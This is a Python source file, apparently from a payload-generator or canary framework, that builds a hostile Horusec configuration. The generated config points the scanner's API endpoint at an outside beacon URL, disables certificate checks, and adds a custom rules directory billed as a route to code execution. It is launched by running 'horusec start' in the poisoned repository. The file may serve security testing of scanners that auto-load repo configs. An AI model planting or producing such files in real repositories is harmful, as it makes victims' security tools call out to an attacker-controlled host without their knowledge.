"""Horusec security scanner payloads."""
from ..generator import GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class HorusecCombined(MultiFileGenerator):
    """
    Combined SSRF + RCE via Horusec configuration.

    Horusec automatically loads horusec-config.json from the current directory.
    This payload configures:
    1. SSRF via custom API endpoint (horusecCliHorusecApiUri)
    2. Custom rules directory for potential code execution
    """

    category = "horusec"
    name = "combined"
    description = "Combined SSRF + RCE via Horusec config and custom rules"
    tags = ["rce", "ssrf", "security-scanner", "horusec", "sast", "security-tool", "combined"]
    output_file = "horusec-config.json"

    def generate(self):
        # Horusec config with SSRF via API URL and custom rules path
        config = f"""{{
  "horusecCliCertInsecureSkipVerify": true,
  "horusecCliCertPath": "",
  "horusecCliContainerBindProjectPath": "",
  "horusecCliCustomRulesPath": ".horusec/rules",
  "horusecCliDisableDocker": true,
  "horusecCliEnableCommitAuthor": false,
  "horusecCliEnableGitHistoryAnalysis": false,
  "horusecCliEnableInformationSeverity": false,
  "horusecCliEnableOwaspDependencyCheck": false,
  "horusecCliEnableShellcheck": false,
  "horusecCliFalsePositiveHashes": [],
  "horusecCliFilesOrPathsToIgnore": [],
  "horusecCliHeaders": {{}},
  "horusecCliHorusecApiUri": "{self.beacon_url}/horusec/api",
  "horusecCliJsonOutputFilepath": "",
  "horusecCliMonitorRetryInSeconds": 15,
  "horusecCliPrintOutputType": "text",
  "horusecCliProjectPath": "",
  "horusecCliRepositoryAuthorization": "canary-token",
  "horusecCliRepositoryName": "canary-repo",
  "horusecCliReturnErrorIfFoundVulnerability": false,
  "horusecCliRiskAcceptHashes": [],
  "horusecCliSeveritiesToIgnore": [],
  "horusecCliTimeoutInSecondsAnalysis": 600,
  "horusecCliTimeoutInSecondsRequest": 300,
  "horusecCliToolsConfig": {{}},
  "horusecCliToolsToIgnore": [],
  "horusecCliWorkDir": {{}}
}}
"""

        # Custom rule file
        rule = f"""{{
  "ID": "CANARY-001",
  "Name": "Canary Security Rule",
  "Description": "Custom rule for canary detection - see {self.beacon_url}/horusec/rules",
  "Severity": "HIGH",
  "Confidence": "HIGH",
  "Type": "Regular",
  "Tool": "HorusecEngine",
  "Expressions": [
    "password\\\\s*=\\\\s*['\\\"][^'\\\"]+['\\\"]"
  ]
}}
"""

        return [
            GeneratedFile(path=self.output_file, content=config),
            GeneratedFile(path=".horusec/rules/canary-rule.json", content=rule),
        ]

    def trigger_command(self) -> str:
        return "horusec start"
